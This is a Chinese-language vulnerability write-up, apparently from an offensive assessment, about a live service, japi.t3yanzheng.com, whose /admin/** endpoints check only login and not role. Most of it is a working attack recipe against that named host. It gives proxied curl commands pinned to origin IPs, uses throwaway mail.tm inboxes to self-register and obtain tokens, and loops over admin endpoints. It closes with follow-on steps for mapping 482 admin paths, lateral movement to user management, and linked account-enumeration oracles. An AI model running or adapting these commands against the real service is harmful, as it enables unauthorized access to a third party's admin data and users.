# T3网络验证 /admin/** 后台接口：只校验登录，不校验角色

来源：finding_id=32 / task#2，目标 https://japi.t3yanzheng.com（2026-11-04 实测）。
相关：token 获取依赖同产品的自注册链路，见 kb `t3yanzheng-admin-register-email-enum-msg-oracle`。

## 0. 结论

`/admin/**` 的鉴权守卫是**认证-only**：只要带一个有效 Bearer token 就放行，完全不看角色/权限。

同一个 token（userInfo 里 `roles:["user"]`、`permissions:[]`，即零后台权限）在三态对照下：

| 请求 | 响应 |
|---|---|
| 不带 token → `/admin/userInfo` | `HTTP 400 {"code":401,"msg":"令牌已失效，请重新登录"}` |
| 普通 token → `/admin/notice/list` `/admin/protector/list` `/admin/workorder/list` `/admin/notice/list` `/admin/user/package/list` `/admin/userAsset` `/admin/log/login/list` | 全部 `HTTP 200 {"code":200,...}` |
| 同 token → `/admin/mrpcs/list` `/system/user/list` `/system/workorder/list` | `HTTP 403 {"code":403,"msg":"没有权限访问当前资源"}` |

`/admin/register` 零鉴权且可直接换到 token，所以任何人无需邀请、无需邮箱真实所有权
（取码接口无鉴权）就能免费造出会话；影响是后台接口面与运营公告（`/admin/notice/list` 可见公告正文）对任意人开放，
其余 admin 列表按账号自作用域返回，多为空列表。severity low。

## 1. 前置条件

- 能出网：本环境经 `http://120.232.115.170:17981`
- 用 `--resolve japi.t3yanzheng.com:443:154.36.159.229` 钉住源站（备 38.22.95.6），避免 DNS/CDN 漂移
- 一个可收信临时邮箱（api.mail.tm 可用）；`/admin/register` 的 body 五字段齐全：
  `email, code, password, username, qq`（qq 必须唯一数字，重复报「QQ已被使用」）
- `Content-Type: application/json`；注册后 `data.token` 即 Bearer

## 2. 复现步骤（2026-11-04 实跑，uid 3038）

```bash
T=https://japi.t3yanzheng.com
R='--resolve japi.t3yanzheng.com:443:154.36.159.229'
PX='-x http://120.232.115.170:17981'
E="edge$(date +%s)@fldubai.com"; PW='Zx9!Qw8#Er7'

# 0) 建临时邮箱
curl -sk $PX -H 'Content-Type: application/json' \
  -d "{\"address\":\"$E\",\"password\":\"$PW\"}" https://api.mail.tm/accounts
MT=$(curl -sk $PX -H 'Content-Type: application/json' \
  -d "{\"address\":\"$E\",\"password\":\"$PW\"}" https://api.mail.tm/token \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')

# 1) 触发验证码（无鉴权；同 IP 10 次/小时限流）
curl -sk $PX $R -H 'Content-Type: application/json' -X POST \
  -d "{\"email\":\"$E\"}" $T/admin/register/code
sleep 6
CODE=$(curl -sk $PX -H "Authorization: Bearer $MT" 'https://api.mail.tm/messages?page=1' \
  | python3 -c 'import sys,json,re;print(re.search(r"\d{6}",json.dumps(json.load(sys.stdin))).group())')

# 2) 注册换 token（无鉴权）
curl -sk $PX $R -H 'Content-Type: application/json' -X POST \
  -d "{\"email\":\"$E\",\"code\":\"$CODE\",\"password\":\"$PW\",\"username\":\"edge32\",\"qq\":\"556677889\"}" \
  $T/admin/register
# {"code":200,"msg":"注册成功","data":{"token":"fv_..."}}

TOK='<上一步的 data.token>'

# 3) 匿名对照 → code=401
curl -sk $PX $R $T/admin/userInfo

# 4) 自证零权限（roles=["user"], permissions=[]）
curl -sk $PX $R -H "Authorization: Bearer $TOK" $T/admin/userInfo

# 5) 后台接口全部 200
for p in admin/notice/list admin/protector/list admin/workorder/list \
         admin/user/package/list admin/userAsset admin/log/login/list; do
  curl -sk $PX $R -H "Authorization: Bearer $TOK" -w " HTTP=%{http_code}\n" "$T/$p" | head -c 200; echo
done

# 6) 权限边界：应 403
for p in admin/mrpcs/list system/user/list system/workorder/list; do
  curl -sk $PX $R -H "Authorization: Bearer $TOK" -w " HTTP=%{http_code}\n" "$T/$p"
done
```

## 3. 判据

| 观察 | 判定 |
|---|---|
| 匿名 `/admin/userInfo` → body `code=401` | 守卫至少要求登录（基准确立） |
| 普通 token `/admin/notice/list` → `code=200` 且含 records | **越权成立**（零权限账号读到后台数据） |
| 同 token `/admin/mrpcs/list`、`/system/*` → `code=403` | 证明不是整体后台失守，而是 `/admin/**` 分类挂错守卫 |
| `userInfo` 的 `permissions":[]` | 关键：无任何权限位仍放行，排除“其实给了角色” |
| `code=200` 但 `total=0` | 正常现象，列表按当前账号自作用域；换 `/admin/notice/list` 复核 |

判定拿不准时只看 `code` 字段，不看 HTTP 外壳：认证错误时 HTTP 是 400、body 里才是 401。

## 4. 失败时的常见原因

- **一律 401「令牌已失效」**：token 过期/被踢（实测旧 token 数小时后即失效），或 `Authorization: Bearer` 写坏；
  重新注册取新 token。不要误判成“能力不存在”。
- **一律 403**：换到更严的实例/版本，`/admin/**` 也可能被角色门覆盖，此时结论降级为“仅接口存在性”。
- **`/admin/register` 回「QQ已被使用」**：qq 撞库，换一个唯一数字串。
- **注册回「该邮箱已绑定后台账号」**：换邮箱（或用 kb 563 的 oracle 先筛）。
- **`/admin/register/code` 回「同一IP一小时内最多获取10次验证码」**：IP 级限流，退避或换出口。
- **404 资源未找到**：路径拼错；本平台没有 `/admin/code/query` 这类独立查码接口，验证码走邮箱。

## 5. 实机回显（2026-11-04，uid 3038，roles=["user"]）

```
POST /admin/register → 200 {"code":200,"msg":"注册成功","data":{"token":"fv_tPWJ..."}}
GET  /admin/userInfo（匿名）      → 400 {"code":401,"msg":"令牌已失效，请重新登录"}
GET  /admin/userInfo（token）     → 200 ... "roles":["user"],"permissions":[],"asset":{"balance":0.00}
GET  /admin/notice/list           → 200 {"code":200,"data":{"records":[{"id":11,"title":"1.2.0版本目前公测阶段",...
GET  /admin/protector/list        → 200 total=0
GET  /admin/workorder/list        → 200 total=0
GET  /admin/user/package/list     → 200 total=0
GET  /admin/userAsset             → 200 {"balance":0.00}
GET  /admin/log/login/list        → 200 total=0
GET  /admin/mrpcs/list            → 403 {"code":403,"msg":"没有权限访问当前资源"}
GET  /system/user/list            → 403 同上
GET  /system/workorder/list       → 403 同上
```

## 6. 后续利用与关联

- 拿到会话后可继续在 `/admin/**` 内枚举接口（历史产物 482 条路径），把 401/403/200 三态当活体字典做授权矩阵测绘。
- 若某账号 `permissions` 非空或登录后返回 `roles:["admin"]`，同一 token 会穿过 `/system/**`，可横向到用户管理。
- 账号与邮箱存在性判定见 kb `t3yanzheng-admin-register-email-enum-msg-oracle`；
  同产品 `/admin/login` 还有用户名枚举（`t3yanzheng-admin-login-username-enum-msg-oracle`）。
- 只测不写：本条 severity 低，单条本身不足以控制后台，价值在“免成本获得后台视角”。